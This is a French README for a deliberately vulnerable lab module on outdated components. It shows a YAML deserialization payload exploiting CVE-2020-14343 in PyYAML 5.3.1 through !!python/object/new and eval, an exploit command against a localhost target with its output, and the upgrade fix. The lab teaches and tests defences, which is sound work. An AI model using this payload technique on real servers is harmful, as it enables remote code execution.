# A06 — Composants vulnérables et obsolètes (Vulnerable and Outdated Components)

> **[CWE-1104](https://cwe.mitre.org/data/definitions/1104.html) Use of Unmaintained Third Party Components · [CWE-502](https://cwe.mitre.org/data/definitions/502.html) Deserialization of Untrusted Data**
>
> Version vulnérable : `http://127.0.0.1:5000/a06/vuln/` · version corrigée : `http://127.0.0.1:5000/a06/fixed/`
> Write-up détaillé : [`docs/writeups/a06.md`](../docs/writeups/a06.md)

## Principe

Le code de l'application est « correct » selon la documentation de l'époque, mais il s'appuie
sur **PyYAML 5.3.1**, affectée par **[CVE-2020-14343](https://nvd.nist.gov/vuln/detail/CVE-2020-14343)**
(GHSA-8q59-q68h-6hv4, PYSEC-2021-142, CVSS 9.8) : `yaml.load(..., Loader=FullLoader)` accepte encore
les balises `!!python/object/new`, ce qui permet d'appeler n'importe quelle fonction Python.
Un simple fichier de configuration piégé exécute du code sur le serveur.

La version vulnérable est installée **à part**, dans `vuln_vendor/` (ignoré par Git), et chargée
sous le nom `vuln_yaml` : le reste du lab garde PyYAML 6.

## Scénario d'attaque pas à pas

0. Installer la dépendance obsolète (une fois) :
   ```bash
   python -m a06_vulnerable_components.vuln_install
   ```
1. L'attaquant relève la version des composants (`/a06/vuln/about`) : PyYAML 5.3.1.
2. Il cherche la version dans la base CVE : CVE-2020-14343, corrigée en 5.4.
3. Il importe ce document YAML (charge utile **inoffensive** : elle calcule une chaîne) :
   ```yaml
   !!python/object/new:tuple
   - !!python/object/new:map
     - !!python/name:eval
     - [ "'A06-PWNED-' + str(6*7)" ]
   ```
   Le serveur renvoie `A06-PWNED-42` : `eval()` a été exécuté côté serveur.

```bash
python -m a06_vulnerable_components.exploit --target http://127.0.0.1:5000/a06/vuln
```

## Preuve

Sortie réelle de l'exploit sur la **version vulnérable** (code de sortie `0`) :

```text
[A06] cible : http://127.0.0.1:5000/a06/vuln
  - Version de PyYAML détectée : 5.3.1
  - Version < 5.4 : vulnérable à CVE-2020-14343 (base NVD / GHSA-8q59-q68h-6hv4)
  - POST /import avec un YAML piégé -> HTTP 200
==> EXPLOIT RÉUSSI — cible vulnérable
  * Exécution de code côté serveur : eval() appelé via !!python/object/new
```

Même exploit sur la **version corrigée** (code de sortie `2`) :

```text
[A06] cible : http://127.0.0.1:5000/a06/fixed
  - Version de PyYAML détectée : 6.0.5
  - POST /import avec un YAML piégé -> HTTP 200
==> EXPLOIT BLOQUÉ
```

Ces deux résultats sont vérifiés automatiquement à chaque push par
[`tests/test_exploits.py`](../tests/test_exploits.py).

## Correctif

**Mise à jour du composant** : PyYAML 6.0.5 (épinglé dans [`requirements.txt`](../requirements.txt)).
Le code de la version corrigée appelle volontairement la même fonction que la version vulnérable,
pour montrer que c'est la mise à jour qui ferme la faille.

Preuve par l'audit de dépendances :

```text
$ pip-audit -r a06_vulnerable_components/requirements-vuln.txt
Found 2 known vulnerabilities in 1 package
Name   Version ID             Fix Versions
------ ------- -------------- ------------
pyyaml 5.3.1   PYSEC-2021-142 5.4
pyyaml 5.3.1   PYSEC-2021-142 5.4

$ pip-audit -r requirements.txt
No known vulnerabilities found
```

La CI exécute ces deux commandes à chaque push (le premier audit **doit** trouver la CVE, le second
doit être vide).

## Ce qui reste à faire en production

- Utiliser `yaml.safe_load` : on ne désérialise jamais d'objets Python depuis une source non fiable, quelle que soit la version.
- Inventaire des dépendances (SBOM CycloneDX), Dependabot/Renovate, `pip-audit` et `npm audit` bloquants en CI.
- Politique de mise à jour (délai maximal selon la criticité CVSS) et suppression des dépendances inutilisées.

## Fichiers

| Fichier | Rôle |
|---|---|
| [`vuln_app.py`](vuln_app.py) | application vulnérable (ne jamais réutiliser) |
| [`fixed_app.py`](fixed_app.py) | application corrigée (n'importe jamais le code vulnérable) |
| [`exploit.py`](exploit.py) | exploit reproductible : `0` = vulnérable, `2` = bloqué, `3` = cible refusée |
